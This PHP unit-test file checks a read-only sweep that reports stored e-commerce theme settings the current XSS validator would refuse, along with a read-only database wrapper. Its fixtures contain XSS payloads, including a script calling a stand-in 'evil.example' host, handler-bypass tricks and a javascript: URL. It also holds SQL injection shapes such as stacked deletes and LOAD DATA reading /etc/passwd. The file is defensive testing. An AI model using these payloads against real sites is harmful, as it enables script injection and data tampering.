<?php

namespace Tests\Unit\Security;

use App\Support\Theme\ThemeSettingValidator;
use PHPUnit\Framework\Attributes\DataProvider;
use Tests\Support\Security\ReadOnlyPdoConnection;
use Tests\Support\Security\ThemeSettingRetroSweep;
use Tests\TestCase;

/**
 * `GAP-392`, THE RETRO-VALIDATION LIMB -- THE INSTRUMENT'S OWN TESTS.
 * =================================================================================================
 *
 * WHAT THE OWNER DECIDED, AND THE BOUNDARY OF IT. `GAP-392` is closed for the RULE: the event-handler
 * expression in `App\Support\Theme\ThemeSettingValidator` now refuses every inline-handler spelling
 * Chromium executes. What is still open is that **settings written before that validator existed
 * were never checked**, so `J43`'s `T` disposition is only true of writes made SINCE it landed --
 * and 71 raw-print sites rest on it. Offered a sweep now, a sweep-and-remediate, and a time-bounded
 * deferral, the owner chose **"build a report-only sweep now"**: an instrument that reports which
 * stored values the current rule would refuse and **writes nothing**.
 *
 * So these tests are about an INSTRUMENT, not about a fix. Remediation is a separate decision the
 * owner has explicitly not taken, and nothing here rewrites a stored value.
 *
 * WHY THE INSTRUMENT IS A SCRIPT AND THESE ARE ONLY ITS UNIT TESTS. The run that matters needs a
 * real MySQL (the corpus column is `longtext`, and SQLite's type affinity hides real MySQL defects --
 * CLAUDE.md §3, which is how P01-SEC-13 survived), a throwaway database it creates and drops, and a
 * before/after byte-identical proof. That cannot live in the suite, so it is
 * `tests/Support/Security/bin/report-theme-setting-retro-validation-on-mysql.php`, which states its
 * own preconditions. This file pins the two pieces of logic that CAN be tested in process:
 *
 *   1. `ReadOnlyPdoConnection` -- the handle the sweep is given. It refuses, at runtime, any
 *      statement that is not a read, so "the instrument writes nothing" is enforced rather than
 *      asserted over the source. A source census would be the wrong instrument here anyway: a
 *      census that hunts for dangerous spellings is always short by the one nobody thought of
 *      (CLAUDE.md §3), so the permitted VERBS are enumerated and everything else is refused.
 *   2. `ThemeSettingRetroSweep` -- the classification. It calls `ThemeSettingValidator` itself and
 *      takes its refusal REASONS out of the validator's own constant, so the sweep cannot drift
 *      from the rule it is reporting on. A re-implemented pattern list would under-report the day
 *      the rule changed, which is the exact failure this instrument exists to avoid.
 *
 * A SWEEP THAT REPORTS "0 AFFECTED" IS WORTHLESS UNLESS IT CAN REPORT NON-ZERO. Every case below is
 * a control with a stated expectation, positive or negative, and the positive ones are keyed on the
 * refusal's REASON rather than on the fact of a refusal -- CLAUDE.md records that a refusal asserted
 * without its reason is satisfied by a different rule, a crash, or the storage layer.
 */
final class ThemeSettingRetroSweepTest extends TestCase
{
    /** A theme that really ships `theme_json`, so `ThemeFieldCatalog` has something to answer from. */
    private const THEME = 'stylique';

    /** Measured: `footer_description` is declared `textarea` and `blog_title` `text` in all three themes. */
    private const FREE_TEXT_FIELD = 'footer_description';

    /** Measured: `slider_repeater` is declared `slider` -- a repeater whose value is a JSON string. */
    private const REPEATER_FIELD = 'slider_repeater';

    private function sweep(array $activeThemeByStore = []): ThemeSettingRetroSweep
    {
        return new ThemeSettingRetroSweep(new ThemeSettingValidator(), null, $activeThemeByStore);
    }

    // =============================================================================================
    //  1. THE READ-ONLY HANDLE -- "the instrument writes nothing", enforced
    // =============================================================================================

    public function test_the_read_only_handle_admits_a_read(): void
    {
        $handle = new ReadOnlyPdoConnection($this->memory());

        $this->assertSame(1, (int) $handle->column('SELECT 1'),
            'the handle must still be able to READ, or every refusal below is satisfied by a handle '
            . 'that does nothing at all');
    }

    #[DataProvider('writeStatementProvider')]
    public function test_the_read_only_handle_refuses_every_write(string $sql, string $what): void
    {
        $handle = new ReadOnlyPdoConnection($this->memory());

        try {
            $handle->rows($sql);
            $this->fail("the read-only handle accepted {$what}: {$sql}");
        } catch (\RuntimeException $e) {
            $this->assertStringStartsWith(ReadOnlyPdoConnection::VIOLATION, $e->getMessage(),
                "the handle refused {$what}, but not as a read-only violation -- a refusal that "
                . 'comes from the driver, a syntax error or a missing table is not this control '
                . "working. Message: {$e->getMessage()}");
        }
    }

    /** @return iterable<string, array{0: string, 1: string}> */
    public static function writeStatementProvider(): iterable
    {
        yield 'update' => ["UPDATE theme_customizes SET value = 'x'", 'an UPDATE'];
        yield 'delete' => ['DELETE FROM theme_customizes', 'a DELETE'];
        yield 'insert' => ["INSERT INTO theme_customizes (name) VALUES ('x')", 'an INSERT'];
        yield 'replace' => ["REPLACE INTO theme_customizes (name) VALUES ('x')", 'a REPLACE'];
        yield 'truncate' => ['TRUNCATE TABLE theme_customizes', 'a TRUNCATE'];
        yield 'drop' => ['DROP TABLE theme_customizes', 'a DROP'];
        yield 'alter' => ['ALTER TABLE theme_customizes ADD COLUMN x INT', 'an ALTER'];
        yield 'create' => ['CREATE TABLE x (id INT)', 'a CREATE'];
        yield 'grant' => ['GRANT ALL ON *.* TO x', 'a GRANT'];
        yield 'set' => ['SET autocommit = 0', 'a SET'];
        yield 'call' => ['CALL some_procedure()', 'a CALL'];
        yield 'load' => ["LOAD DATA INFILE '/etc/passwd' INTO TABLE x", 'a LOAD DATA'];

        /*
         * A WRITE HIDDEN BEHIND A PERMITTED VERB. Three shapes, each of which would pass a guard
         * that only looked at the first word of the raw string:
         */
        yield 'stacked after a select' => ['SELECT 1; DELETE FROM theme_customizes', 'a stacked DELETE'];
        yield 'leading line comment' => ["-- SELECT\nDELETE FROM theme_customizes", 'a DELETE behind a line comment'];
        yield 'leading block comment' => ['/* SELECT */ UPDATE theme_customizes SET value = 1', 'an UPDATE behind a block comment'];
        yield 'with-clause write' => ['WITH t AS (SELECT 1) DELETE FROM theme_customizes', 'a CTE DELETE'];
        yield 'select into outfile' => ["SELECT * FROM theme_customizes INTO OUTFILE '/tmp/x'", 'a SELECT ... INTO OUTFILE'];
        yield 'empty' => ['', 'an empty statement'];
    }

    /**
     * THE HANDLE IS THE ONLY WAY IN, which is what makes the refusals above load-bearing.
     *
     * A guard that can be stepped around by asking for the inner PDO is decoration. This asserts
     * the class exposes no accessor for it -- the harness's fixture writes go through a SEPARATE,
     * writable connection that the sweep is never handed.
     */
    public function test_the_handle_does_not_hand_back_a_writable_connection(): void
    {
        $reflection = new \ReflectionClass(ReadOnlyPdoConnection::class);

        $leaks = [];

        foreach ($reflection->getMethods(\ReflectionMethod::IS_PUBLIC) as $method) {
            $type = $method->getReturnType();

            if ($type instanceof \ReflectionNamedType && ltrim($type->getName(), '\\') === 'PDO') {
                $leaks[] = $method->getName();
            }
        }

        $this->assertSame([], $leaks,
            'ReadOnlyPdoConnection returns the raw PDO from ' . implode(', ', $leaks)
            . ' -- a caller can then write through it and the guard is decoration');
    }

    // =============================================================================================
    //  2. POSITIVE CONTROLS -- the sweep can report non-zero, and names the right limb
    // =============================================================================================

    #[DataProvider('knownBadProvider')]
    public function test_a_known_bad_stored_value_is_reported_with_the_rule_that_refuses_it(
        string $field,
        string $value,
        string $expectedReason,
        string $expectedKind,
        string $what
    ): void {
        $verdict = $this->sweep()->judge(7, self::THEME, $field, $value);

        $this->assertTrue($verdict['refused'],
            "the sweep did NOT report {$what}. A sweep that cannot report this value cannot report "
            . 'any value, and its "0 affected" would mean nothing');

        $this->assertSame($expectedReason, $verdict['reason'],
            "the sweep reported {$what} under the wrong rule. A refusal asserted without its REASON "
            . 'is satisfied by a different limb, so the breakdown the owner decides on would be wrong');

        $this->assertSame($expectedKind, $verdict['kind'],
            "the sweep classified {$what} into the wrong kind -- a markup refusal and an allowlist "
            . 'refusal are different decisions for the owner');
    }

    /** @return iterable<string, array{0: string, 1: string, 2: string, 3: string, 4: string}> */
    public static function knownBadProvider(): iterable
    {
        $handler = 'contains an inline event handler attribute (onclick, onerror and similar)';
        $tag = 'contains an HTML tag that can execute or exfiltrate (<script>, <iframe>, <style> and similar)';
        $scheme = 'contains an executable URL scheme (javascript: or vbscript:)';

        /*
         * GAP-392's OWN FINDING: a `>` inside a QUOTED attribute value. The interesting legacy rows
         * are not only the obvious `onerror=` strings, and this is the shape round 2 closed.
         */
        yield 'a handler behind a quoted angle bracket' => [
            self::FREE_TEXT_FIELD, '<img alt=">" onerror=confirm(1)>', $handler, ThemeSettingRetroSweep::KIND_MARKUP,
            "GAP-392's own shape: a handler reached past a `>` inside a quoted attribute value",
        ];

        // Round 1's shape: HTML5 ends a tag name on a solidus as well as on whitespace.
        yield 'a handler behind a solidus' => [
            self::FREE_TEXT_FIELD, '<img/onerror=confirm(1)>', $handler, ThemeSettingRetroSweep::KIND_MARKUP,
            'a handler separated from the tag name by a solidus',
        ];

        yield 'a script block' => [
            self::FREE_TEXT_FIELD, '<script>fetch("//evil.example")</script>', $tag, ThemeSettingRetroSweep::KIND_MARKUP,
            'a stored <script> block',
        ];

        yield 'an executable scheme' => [
            self::FREE_TEXT_FIELD, '<a href="JavaScript:confirm(1)">x</a>', $scheme, ThemeSettingRetroSweep::KIND_MARKUP,
            'a stored javascript: URL scheme',
        ];

        yield 'a NUL byte' => [
            self::FREE_TEXT_FIELD, "before\x00after", 'contains a NUL byte', ThemeSettingRetroSweep::KIND_MARKUP,
            'a stored NUL byte',
        ];

        /*
         * A REPEATER LEAF. The validator decodes a `slider` value and checks its leaf strings, so
         * the sweep inherits that -- and the reason arrives wrapped (`contains an entry that ...`),
         * which is the composition the sweep has to unwrap to classify the limb. Without this case
         * a repeater row would be counted as "other" and the markup figure would be short.
         */
        yield 'a handler inside a repeater leaf' => [
            self::REPEATER_FIELD,
            '[{"big_text":"<img alt=\">\" onerror=confirm(1)>","content":"ok"}]',
            'contains an entry that ' . $handler,
            ThemeSettingRetroSweep::KIND_MARKUP,
            'a handler inside a repeater leaf string',
        ];

        // A name no theme declares: refused, but by the ALLOWLIST and not by a markup rule.
        yield 'a name the theme does not declare' => [
            'a_setting_no_theme_declares', 'perfectly ordinary text',
            'is not a field this theme declares', ThemeSettingRetroSweep::KIND_OTHER,
            'a stored row for a setting this theme no longer declares',
        ];
    }

    /**
     * THE `preg_match()` FAIL-OPEN, WHICH IS THE ONE A SWEEP GETS WRONG QUIETLY.
     *
     * `preg_match()` has THREE outcomes and returns **`false`** when PCRE gives up -- measured at
     * about 24.5 KiB of quote-dense text inside one tag, well under the 256 KiB value ceiling and so
     * reachable by a stored value. A sweep that reads `false` as "clean" under-reports exactly the
     * values most likely to be dangerous. The validator fails closed with its own stated reason, and
     * this asserts the sweep PROPAGATES that rather than flattening it into "no finding" -- and
     * that it is counted as its own kind, because "the rule could not decide" is a different fact
     * for the owner from "this is markup".
     */
    public function test_a_value_the_engine_cannot_judge_is_reported_as_undecidable_not_as_clean(): void
    {
        $verdict = $this->sweep()->judge(7, self::THEME, self::FREE_TEXT_FIELD, $this->quoteDenseValue());

        $this->assertTrue($verdict['refused'],
            'the sweep read a PCRE give-up as a clean value. That is the fail-open this instrument '
            . 'must not reproduce: the values PCRE gives up on are the large, quote-dense ones');

        $this->assertSame(ThemeSettingValidator::ENGINE_GAVE_UP, $verdict['reason'],
            'the undecidable value was reported under some other rule, so the owner would read it '
            . 'as a markup finding rather than as "the rule cannot decide this one"');

        $this->assertSame(ThemeSettingRetroSweep::KIND_UNDECIDABLE, $verdict['kind']);
    }

    /** A premise for the case above: this value really does make PCRE give up, here and now. */
    public function test_premise_the_quote_dense_value_really_does_defeat_pcre(): void
    {
        $pattern = null;

        foreach (ThemeSettingRetroSweep::markupReasons() as $expression => $reason) {
            if (str_contains($reason, 'inline event handler')) {
                $pattern = $expression;
            }
        }

        $this->assertNotNull($pattern, 'the event-handler rule is no longer in the validator\'s own table');

        $this->assertFalse(preg_match($pattern, $this->quoteDenseValue()),
            'preg_match() no longer returns false for this value, so the undecidable case above is '
            . 'passing for the wrong reason. The threshold depends on pcre.jit and '
            . 'pcre.backtrack_limit -- re-measure and resize the fixture rather than deleting the case');
    }

    // =============================================================================================
    //  3. NEGATIVE CONTROLS -- ordinary merchant copy is not reported
    // =============================================================================================

    #[DataProvider('knownGoodProvider')]
    public function test_ordinary_stored_content_is_not_reported(string $field, string $value, string $what): void
    {
        $verdict = $this->sweep()->judge(7, self::THEME, $field, $value);

        $this->assertFalse($verdict['refused'],
            "the sweep reported {$what} as affected. Over-reporting is the S-09 failure mode this "
            . 'whole area exists to avoid, and it would turn the owner\'s number into noise. '
            . 'Reported reason: ' . (string) $verdict['reason']);
    }

    /** @return iterable<string, array{0: string, 1: string, 2: string}> */
    public static function knownGoodProvider(): iterable
    {
        yield 'the word alert' => [self::FREE_TEXT_FIELD, 'Smart alerts for shoppers', 'ordinary copy containing "alerts"'];
        yield 'the word javascript' => [self::FREE_TEXT_FIELD, 'Get javascript tips weekly', 'ordinary copy containing "javascript" as a word'];
        yield 'data as prose' => [self::FREE_TEXT_FIELD, 'Big data: our approach', 'the phrase "Big data:"'];
        yield 'metadata as prose' => [self::FREE_TEXT_FIELD, 'metadata: see below', 'the word "metadata:"'];
        yield 'an ampersand' => [self::FREE_TEXT_FIELD, 'Alert & Co, since 1994', 'a trading name with an ampersand'];
        yield 'arabic copy' => [self::FREE_TEXT_FIELD, 'تسوق الآن واحصل على خصم ٢٠٪', 'Arabic merchant copy'];

        /*
         * The value the TOLERANT form of the fix was rejected over: a link followed by prose
         * containing an `=`. Ordinary merchant copy, and refusing it would be the S-09 failure mode.
         */
        yield 'a link followed by prose with an equals sign' => [
            self::FREE_TEXT_FIELD, '<a href="/x">x one = 1</a>', 'a link followed by prose containing "="',
        ];

        yield 'legacy markup that is not executable' => [
            self::FREE_TEXT_FIELD, '<p>Legacy <b>HTML</b> already stored</p>',
            'the legacy markup the validator\'s own docblock records as present in the corpus',
        ];

        yield 'a valid repeater' => [
            self::REPEATER_FIELD, '[{"big_text":"Summer","content":"Shop now","image":"uploads/1/a.png"}]',
            'a well-formed repeater with no markup in any leaf',
        ];

        yield 'an empty value' => [self::FREE_TEXT_FIELD, '', 'an empty stored value'];
    }

    public function test_a_null_stored_value_is_not_reported(): void
    {
        $verdict = $this->sweep()->judge(7, self::THEME, self::FREE_TEXT_FIELD, null);

        $this->assertFalse($verdict['refused'],
            'a NULL `value` column was reported as affected. The column is nullable and a NULL is '
            . 'not stored markup');
    }

    // =============================================================================================
    //  4. REACHABILITY -- the second axis the owner's number is broken down by
    // =============================================================================================

    /**
     * THE MAP IS DERIVED FROM THE `J43` CENSUS, NOT FROM A HAND LIST.
     *
     * The 71 sites the `T` disposition covers are the ones this limb is about, so the reachability
     * tiers are read out of `UnescapedOutputCensusTest::INVENTORY` -- the same inventory whose `T`
     * entries the claim rests on. A hand-maintained list of "settings printed raw" would be the
     * second source of truth that drifts the first time a theme view changes.
     */
    public function test_the_reachability_map_comes_from_the_census_and_is_not_empty(): void
    {
        $map = ThemeSettingRetroSweep::rawPrintMap($this->root());

        $this->assertNotSame([], $map['storefront'],
            'the storefront raw-print set is empty, so every row would be classified as unreachable '
            . 'and the reachability breakdown would be a column of zeroes. Either the census moved '
            . 'or the extractor stopped matching');

        $this->assertArrayHasKey('footer_description', $map['storefront'],
            'footer_description is printed raw by all three themes\' footers in the census; if the '
            . 'extractor cannot find it, it is not reading the inventory the claim rests on');

        $this->assertNotSame([], $map['storefrontLeaf'],
            'no repeater-leaf chain was resolved. `@foreach (json_decode($themeSettings[...]), true) '
            . 'as $v)` then `{!! $v[...] !!}` is how the sliders print, and a sweep blind to it '
            . 'would report every repeater as unreachable');

        $this->assertContains(self::REPEATER_FIELD, array_keys($map['storefrontLeaf']));
    }

    public function test_a_setting_printed_raw_on_the_storefront_is_classified_as_such(): void
    {
        $verdict = $this->sweep()->judge(7, self::THEME, self::FREE_TEXT_FIELD, '<script>x</script>');

        $this->assertSame(ThemeSettingRetroSweep::REACH_STOREFRONT_NAMED, $verdict['reach']);
    }

    public function test_a_repeater_whose_leaves_print_raw_is_classified_as_such(): void
    {
        $verdict = $this->sweep()->judge(7, self::THEME, self::REPEATER_FIELD,
            '[{"big_text":"<script>x</script>"}]');

        $this->assertSame(ThemeSettingRetroSweep::REACH_STOREFRONT_LEAF, $verdict['reach']);
    }

    public function test_a_setting_no_raw_print_site_names_is_not_claimed_to_be_reachable(): void
    {
        $verdict = $this->sweep()->judge(7, self::THEME, 'a_setting_no_theme_declares', '<script>x</script>');

        $this->assertSame(ThemeSettingRetroSweep::REACH_NOT_FOUND, $verdict['reach'],
            'the sweep claimed a raw-print site for a name no site names. The honest tier is "no '
            . 'raw-print site FOUND", which is what the blind-spot block in the report is for');
    }

    /**
     * THE INSTRUMENT DECLARES WHAT IT CANNOT SEE, every run.
     *
     * Two shapes defeat expression-level extraction: a COMPUTED subscript
     * (`$settings[$section . '_' . $field]`, which the merchant's editor really uses) and a loop
     * variable whose source the extractor could not trace back to a setting. CLAUDE.md §7: state
     * what was read **and what was not**. A reachability figure with a silent blind spot is the
     * census failure this project has recorded four times.
     */
    public function test_the_map_reports_its_own_blind_spots_rather_than_hiding_them(): void
    {
        $map = ThemeSettingRetroSweep::rawPrintMap($this->root());

        $this->assertNotSame([], $map['computedSubscriptSites'],
            'the extractor found no computed-subscript site. `theme_customize/customize.blade.php` '
            . 'prints a repeater value through `$settings[$json_setting[...] . "_" . $fields[...]]`, '
            . 'so if this is empty the extractor has stopped recognising the shape it cannot resolve '
            . '-- and a blind spot that stops being reported is worse than one that is');

        $this->assertNotSame([], $map['unresolvedLeafSites'],
            'the extractor resolved every loop variable, which would be good news -- but '
            . '`$page_json->checkout_page->...` and `$abouts_counter->content` are in the T set and '
            . 'come from neither a theme setting subscript nor a traceable foreach. Check the '
            . 'extractor before deleting this assertion');
    }

    // =============================================================================================
    //  5. THE WHOLE SWEEP -- the shape of the number the owner gets
    // =============================================================================================

    public function test_the_sweep_counts_a_mixed_corpus_the_way_the_report_prints_it(): void
    {
        $rows = [
            ['id' => 1, 'store_id' => 7, 'theme_id' => self::THEME, 'name' => self::FREE_TEXT_FIELD, 'value' => 'Our shop, since 1994'],
            ['id' => 2, 'store_id' => 7, 'theme_id' => self::THEME, 'name' => 'blog_title', 'value' => '<img alt=">" onerror=confirm(1)>'],
            ['id' => 3, 'store_id' => 8, 'theme_id' => self::THEME, 'name' => 'category_title', 'value' => '<script>x</script>'],
            ['id' => 4, 'store_id' => 8, 'theme_id' => self::THEME, 'name' => 'a_setting_no_theme_declares', 'value' => 'ordinary'],
        ];

        $report = $this->sweep([7 => self::THEME])->sweep($rows);

        $this->assertSame(4, $report['rows']);
        $this->assertSame(3, $report['refused'], 'three of these four rows are refused by the current rule');
        $this->assertSame(2, $report['byKind'][ThemeSettingRetroSweep::KIND_MARKUP]);
        $this->assertSame(1, $report['byKind'][ThemeSettingRetroSweep::KIND_OTHER]);
        $this->assertSame(0, $report['byKind'][ThemeSettingRetroSweep::KIND_UNDECIDABLE]);

        /*
         * The snapshot consequence, which is the part of the number that is not about a browser:
         * `ThemePublishingService::apply()` RE-VALIDATES a whole snapshot and refuses it entirely if
         * any value fails, so a (store, theme) pair holding one affected row cannot publish or roll
         * back at all. Both pairs here hold one.
         */
        $this->assertSame(['7|' . self::THEME => 1, '8|' . self::THEME => 2], $report['blockedSnapshots']);

        /* Only store 7's theme is the active one in this fixture, so only its rows render. */
        $this->assertSame(1, $report['onActiveTheme'],
            'the active-theme count must follow stores.theme_id: a row on a theme the store does '
            . 'not use is stored but not rendered, and conflating the two overstates the exposure');

        $this->assertSame([], $report['errors']);
    }

    public function test_the_sweep_reports_a_row_it_could_not_judge_instead_of_dropping_it(): void
    {
        /*
         * ONE UNREADABLE ROW MUST NOT END THE RUN, AND MUST NOT BE COUNTED AS CLEAN. A sweep that
         * swallows a throwable reports a SMALLER number for the wrong reason, which is the direction
         * that matters when the number is what the owner decides on. Driven with a row that throws
         * when its `value` is read, which is the shape of a corpus the driver cannot hand back
         * (an invalid byte sequence under a strict connection charset, a column type nobody expected).
         */
        $hostileRow = new class implements \ArrayAccess
        {
            public function offsetExists(mixed $offset): bool
            {
                return true;
            }

            public function offsetGet(mixed $offset): mixed
            {
                if ($offset === 'value') {
                    throw new \RuntimeException('this row could not be read back');
                }

                return $offset === 'store_id' ? 7 : 'blog_title';
            }

            public function offsetSet(mixed $offset, mixed $value): void {}

            public function offsetUnset(mixed $offset): void {}
        };

        $report = (new ThemeSettingRetroSweep())->sweep([$hostileRow]);

        $this->assertCount(1, $report['errors']);
        $this->assertStringContainsString('could not be read back', $report['errors'][0]);
        $this->assertSame(1, $report['rows']);
        $this->assertSame(0, $report['refused'],
            'a row the sweep could not judge must not be counted as refused OR as clean -- it is '
            . 'its own outcome and the report has to show it');
    }

    // =============================================================================================
    //  6. THE DISPOSITION WORDING -- the claim this limb corrects
    // =============================================================================================

    /**
     * `J43`'s `T` DISPOSITION IS TIME-BOUNDED NOW, IN EVERY PLACE IT IS WRITTEN.
     *
     * The validator gates WRITES and never retro-validates, so *"refused at the writer"* is true of
     * writes made SINCE it landed and is an unmeasured claim on any upgraded database. Two documents
     * carry the sentence and **a duplicated claim is only safe if something checks it** (CLAUDE.md
     * §4 records eleven docblocks carrying a stale figure that nothing asserted). So this reads
     * both, in the same test, keyed on the qualifying phrase rather than on a line.
     */
    public function test_the_time_bounded_disposition_is_written_in_both_places(): void
    {
        $qualifier = 'for writes made since the validator landed';

        $dispositions = (new \ReflectionClass(UnescapedOutputCensusTest::class))->getConstant('DISPOSITIONS');

        $this->assertIsArray($dispositions);
        $this->assertArrayHasKey('T', $dispositions);

        $this->assertStringContainsString($qualifier, $dispositions['T'][0],
            'UnescapedOutputCensusTest::DISPOSITIONS still claims theme settings are "refused at '
            . 'the writer" without the time bound. Nothing in GAP-392 makes the unqualified claim '
            . 'true: rows written before the validator existed were never checked, and 71 raw-print '
            . 'sites rest on this sentence');

        $report = (string) file_get_contents($this->root() . '/docs/security/J43-OUTPUT-ESCAPING-CENSUS.md');

        $this->assertStringContainsString($qualifier, $report,
            'docs/security/J43-OUTPUT-ESCAPING-CENSUS.md states the disposition to the owner and no '
            . 'longer carries the time bound');

        $this->assertSame(
            substr_count($report, 'refused at the writer'),
            substr_count($report, 'refused at the writer ' . $qualifier),
            'the J43 report says "refused at the writer" somewhere without the time bound. Every '
            . 'occurrence has to carry it, or the unqualified claim is still on the page the owner '
            . 'reads'
        );
    }

    /**
     * AND THE INSTRUMENT ITSELF EXISTS AND IS EXECUTABLE.
     *
     * Evidence that cannot live in the suite goes in `tests/Support/Security/bin/` as an executable
     * script stating its own preconditions (CLAUDE.md §3). A disposition that points at an
     * instrument nobody can run is the same unmeasured claim in different words.
     */
    public function test_the_instrument_exists_states_its_preconditions_and_is_executable(): void
    {
        $path = $this->root() . '/tests/Support/Security/bin/report-theme-setting-retro-validation-on-mysql.php';

        $this->assertFileExists($path);
        $this->assertTrue(is_executable($path), 'the instrument is not executable');

        $source = (string) file_get_contents($path);

        foreach (['PRECONDITIONS', 'WRITES NOTHING', 'EXIT CODES'] as $heading) {
            $this->assertStringContainsString($heading, $source,
                "the instrument's header no longer states its {$heading}. Two sibling scripts "
                . 'printed a clean bill of health twice for a screen they had never rendered, '
                . 'because their preconditions were undeclared');
        }
    }

    // =============================================================================================

    private function memory(): \PDO
    {
        return new \PDO('sqlite::memory:', null, null, [\PDO::ATTR_ERRMODE => \PDO::ERRMODE_EXCEPTION]);
    }

    private function root(): string
    {
        return dirname(__DIR__, 3);
    }

    /**
     * Quote-dense text inside one tag, sized past the measured PCRE give-up point (~24.5 KiB;
     * binary-searched at 8,185 groups error / 8,184 do not). Built rather than stored so the
     * fixture cannot be mistaken for a real merchant value.
     */
    private function quoteDenseValue(): string
    {
        return '<a ' . str_repeat('"q"', 9000) . '>';
    }
}
